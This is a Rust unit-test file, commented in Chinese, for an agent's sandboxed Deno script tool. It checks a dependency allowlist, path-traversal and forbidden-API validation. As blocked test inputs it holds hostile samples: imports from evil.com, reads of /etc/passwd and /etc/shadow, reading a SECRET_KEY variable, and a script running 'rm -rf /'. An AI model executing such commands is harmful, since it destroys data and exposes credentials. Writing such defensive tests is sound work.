//! 脚本运行时工具单元测试（步骤 7）
//!
//! 聚焦纯逻辑验证：
//! - DependencyAllowlist：白名单匹配
//! - ScriptValidator：安全校验（禁止 API / 依赖白名单 / 路径穿越）
//! - ScriptTool：Tool trait 接口（name / description / schema / read_only）
//! - truncate_output：输出截断（runner 模块内联测试已有，此处覆盖 Tool 接口）

use crate::agent::tool::builtin::script::{DependencyAllowlist, ScriptTool, ScriptValidator};
use crate::agent::tool::{Tool, ToolContext};
use std::path::PathBuf;

fn temp_dir(tag: &str) -> PathBuf {
    static COUNTER: std::sync::atomic::AtomicUsize = std::sync::atomic::AtomicUsize::new(0);
    let n = COUNTER.fetch_add(1, std::sync::atomic::Ordering::SeqCst);
    let dir = std::env::temp_dir().join(format!(
        "facai-script-runtime-test-{}-{}-{}",
        tag,
        std::process::id(),
        n
    ));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    dir
}

// ── DependencyAllowlist ───────────────────────────────────

#[test]
fn 白名单_jsr_标准库前缀匹配() {
    let allowlist = DependencyAllowlist::new();
    assert!(allowlist.is_allowed("jsr:@std/fs"));
    assert!(allowlist.is_allowed("jsr:@std/assert@1.0.0"));
}

#[test]
fn 白名单_node_内置模块匹配() {
    let allowlist = DependencyAllowlist::new();
    assert!(allowlist.is_allowed("node:fs"));
    assert!(allowlist.is_allowed("node:path"));
    assert!(allowlist.is_allowed("node:crypto"));
}

#[test]
fn 白名单_拒绝第三方危险依赖() {
    let allowlist = DependencyAllowlist::new();
    assert!(!allowlist.is_allowed("npm:express"));
    assert!(!allowlist.is_allowed("npm:puppeteer"));
    assert!(!allowlist.is_allowed("https://evil.com/malware.js"));
}

#[test]
fn 白名单_pptxgenjs_放行() {
    // PPTX 生成场景：npm:pptxgenjs 已预装进 Deno 缓存并纳入白名单
    let allowlist = DependencyAllowlist::new();
    assert!(allowlist.is_allowed("npm:pptxgenjs"));
    // 版本限定写法同样命中前缀
    assert!(allowlist.is_allowed("npm:pptxgenjs@3.12.0"));
}

#[test]
fn 白名单_本地相对导入_放行() {
    let allowlist = DependencyAllowlist::new();
    // workspace 内相对导入（如 slide 拆分的 ./slide-01.ts）放行
    assert!(allowlist.is_allowed("./slide-01.ts"));
    assert!(allowlist.is_allowed("./slides/slide-01.ts"));
    // 上级目录穿越（不以 ./ 开头）仍拒绝
    assert!(!allowlist.is_allowed("../escape.ts"));
    // 外部依赖（不以 ./ 开头）仍拒绝
    assert!(!allowlist.is_allowed("npm:express"));
    assert!(!allowlist.is_allowed("https://evil.com/x.js"));
}

// ── ScriptValidator ───────────────────────────────────────

fn ws() -> PathBuf {
    PathBuf::from("/tmp/workspace")
}

#[test]
fn 校验_安全脚本通过() {
    let validator = ScriptValidator::new();
    let code = r#"
        import { parse } from "npm:csv-parse";
        import { createReadStream } from "node:fs";
        console.log("hello");
    "#;
    assert!(validator.validate(code, &ws()).is_ok());
}

#[test]
fn 校验_检测到_deno_command() {
    let validator = ScriptValidator::new();
    let code = "const cmd = new Deno.Command('ls');";
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("禁止进程创建")));
}

#[test]
fn 校验_检测到_deno_listen() {
    let validator = ScriptValidator::new();
    let code = "const listener = Deno.listen({ port: 8080 });";
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("禁止端口监听")));
}

#[test]
fn 校验_检测到动态_import() {
    let validator = ScriptValidator::new();
    let code = r#"const mod = await import("https://evil.com");"#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("禁止动态 import")));
}

#[test]
fn 校验_检测到_deno_env() {
    let validator = ScriptValidator::new();
    let code = "const key = Deno.env.get('SECRET_KEY');";
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("禁止读取环境变量")));
}

#[test]
fn 校验_检测到未授权依赖() {
    let validator = ScriptValidator::new();
    let code = r#"import express from "npm:express";"#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("未授权的依赖：npm:express")));
}

#[test]
fn 校验_检测到上级目录穿越() {
    let validator = ScriptValidator::new();
    let code = r#"const data = readFileSync("../../../etc/passwd");"#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("越权路径")));
}

#[test]
fn 校验_检测到绝对路径越权() {
    let validator = ScriptValidator::new();
    let code = r#"const data = readFileSync("/etc/shadow");"#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("越权路径")));
}

#[test]
fn 校验_多条违规一次性返回() {
    let validator = ScriptValidator::new();
    let code = r#"
        import express from "npm:express";
        eval("evil");
        const data = readFileSync("/etc/passwd");
    "#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.len() >= 3, "应至少有 3 条违规，实际 {} 条", errs.len());
}

#[test]
fn 校验_workspace内相对路径通过() {
    let validator = ScriptValidator::new();
    let code = r#"const data = readFileSync("./data/file.csv");"#;
    assert!(validator.validate(code, &ws()).is_ok());
}

#[test]
fn 校验_本地相对导入放行() {
    let validator = ScriptValidator::new();
    let code = r#"
        import { createSlide } from "./slide-01.ts";
        import { shared } from "./lib/helpers.ts";
    "#;
    assert!(validator.validate(code, &ws()).is_ok());
}

#[test]
fn 校验_本地相对导入_上级穿越仍拦截() {
    let validator = ScriptValidator::new();
    // 以 ./ 开头会过白名单，但含 .. 触发路径穿越拦截（两层交叉兜底）
    let code = r#"import { x } from "./../../secrets.ts";"#;
    let errs = validator.validate(code, &ws()).unwrap_err();
    assert!(errs.iter().any(|e| e.contains("越权路径")), "应拦截越权路径，实际 {errs:?}");
}

// ── ScriptTool（Tool trait 接口） ─────────────────────────

#[test]
fn 工具名称为run_script_by_deno() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    assert_eq!(tool.name(), "run_script_by_deno");
}

#[test]
fn 工具描述包含关键信息() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let desc = tool.description();
    assert!(desc.contains("TypeScript"));
    assert!(desc.contains("workspace"));
}

#[test]
fn 工具schema包含file_path字段() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let schema = tool.schema();
    assert_eq!(schema["type"], "object");
    assert_eq!(schema["properties"]["file_path"]["type"], "string");
    assert!(schema["required"].as_array().unwrap().contains(&serde_json::json!("file_path")));
}

#[test]
fn 工具_read_only为false() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    assert!(!tool.read_only(), "run_script 是有状态工具，read_only 应为 false");
}

// ── ScriptTool.call（纯逻辑路径——不触发 Deno） ─────────

fn make_ctx(ws: PathBuf) -> ToolContext {
    ToolContext {
        session_id: "test_session".into(),
        conversation_id: None,
        tenant_id: 1,
        user_id: 1,
        workspace: ws,
        batch: 0,
        turn: 0,
        skills: None,
    }
}

#[tokio::test]
async fn 缺少file_path返回错误() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let result = tool.call(serde_json::json!({}), &make_ctx(temp_dir("missing"))).await;
    assert!(result.is_error, "缺少 file_path 参数应返回 is_error");
    assert!(result.content.contains("file_path"), "错误信息应提到 file_path，实际：{}", result.content);
}

#[tokio::test]
async fn 非ts扩展名返回错误() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let args = serde_json::json!({"file_path": "scripts/a.py"});
    let result = tool.call(args, &make_ctx(temp_dir("bad-ext"))).await;
    assert!(result.is_error, "非 .ts/.tsx/.js 扩展名应返回 is_error");
    assert!(result.content.contains("仅允许运行 .ts / .tsx / .js"), "错误信息应提到扩展名限制，实际：{}", result.content);
}

#[tokio::test]
async fn js扩展名允许() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    // .js 是允许扩展名，路径越界/缺文件才会报错；不报"扩展名不支持"即视为白名单放行
    let args = serde_json::json!({"file_path": "scripts/a.js"});
    let result = tool.call(args, &make_ctx(temp_dir("js-ext"))).await;
    assert!(!result.content.contains("仅允许运行"), ".js 不应被扩展名白名单拦截，实际：{}", result.content);
}

#[tokio::test]
async fn 越界路径返回错误() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let args = serde_json::json!({"file_path": "../../../etc/passwd.ts"});
    let result = tool.call(args, &make_ctx(temp_dir("escape"))).await;
    assert!(result.is_error, "越界路径应返回 is_error");
    assert!(result.content.contains("越界"), "错误信息应提到越界，实际：{}", result.content);
}

#[tokio::test]
async fn 文件不存在返回读取错误() {
    let tool = ScriptTool::new(PathBuf::from("deno"));
    let args = serde_json::json!({"file_path": "scripts/nope.ts"});
    let result = tool.call(args, &make_ctx(temp_dir("not-found"))).await;
    assert!(result.is_error, "文件不存在应返回 is_error");
    assert!(result.content.contains("读取脚本失败"), "错误信息应提到读取失败，实际：{}", result.content);
}

#[tokio::test]
async fn 文件内容含禁止api返回校验错误() {
    let ws = temp_dir("forbidden");
    let script = ws.join("bad.ts");
    std::fs::write(&script, "Deno.Command(['rm', '-rf', '/'])").unwrap();

    let tool = ScriptTool::new(PathBuf::from("deno"));
    let args = serde_json::json!({"file_path": "bad.ts"});
    let result = tool.call(args, &make_ctx(ws)).await;
    assert!(result.is_error, "禁止 API 应返回 is_error");
    assert!(result.content.contains("安全校验未通过"), "应提到安全校验，实际：{}", result.content);
}

#[tokio::test]
async fn 文件内容含未授权依赖返回校验错误() {
    let ws = temp_dir("dep");
    let script = ws.join("bad.ts");
    std::fs::write(&script, r#"import express from "npm:express";"#).unwrap();

    let tool = ScriptTool::new(PathBuf::from("deno"));
    let args = serde_json::json!({"file_path": "bad.ts"});
    let result = tool.call(args, &make_ctx(ws)).await;
    assert!(result.is_error);
    assert!(result.content.contains("未授权"));
}
